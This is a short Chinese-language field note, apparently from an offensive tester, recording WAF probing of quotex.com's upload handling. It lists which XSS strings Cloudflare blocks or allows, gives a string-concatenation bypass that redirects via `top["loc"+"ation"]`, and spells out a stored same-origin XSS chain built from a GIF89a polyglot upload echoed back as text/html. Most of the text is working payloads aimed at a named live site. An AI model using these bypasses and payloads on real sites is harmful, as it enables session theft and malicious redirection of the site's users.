实测（quotex.com，2026-11-09）：Cloudflare 对 multipart 上传体的 XSS 防护是**关键字黑名单**，不是 HTML 语义过滤。

BLOCK（403 CF 'Attention Required!' 页 5682B）：`<script>`（任意大小写）、`alert(`、`confirm(`、`onerror=document.title=1`、`window.name`、`outerHTML`、`location='https://…'`、`<iframe src=javascript:…>`、文件名含 `../`。
ALLOW（200）：纯文本、`<b>`、`<div>`、`1 < 2`、`onerror=1`、`onerror=name=1`、`onerror=top.name=1`、`<meta http-equiv=refresh content="0;url=//x">`。

绕过：`onerror=top["loc"+"ation"]="//example.com"` —— 用字符串拼接把 location 拆成 `"loc"+"ation"`，避开关键字规则，实测浏览器执行成功。

利用链（配合"上传文件被以 text/html 原样回吐"的回显端点）：上传 `GIF89a;<img src=x onerror=top["loc"+"ation"]="…">`，服务端不改写内容、回读 Content-Type 为 text/html; charset=UTF-8（nosniff 已设但类型即 html），浏览器解析执行 → 同源存储型 XSS。
注意：纯写 `<script>` 会被拦；无引号事件处理器（onerror=1）也放行，可据此构造不依赖括号/关键字的载荷。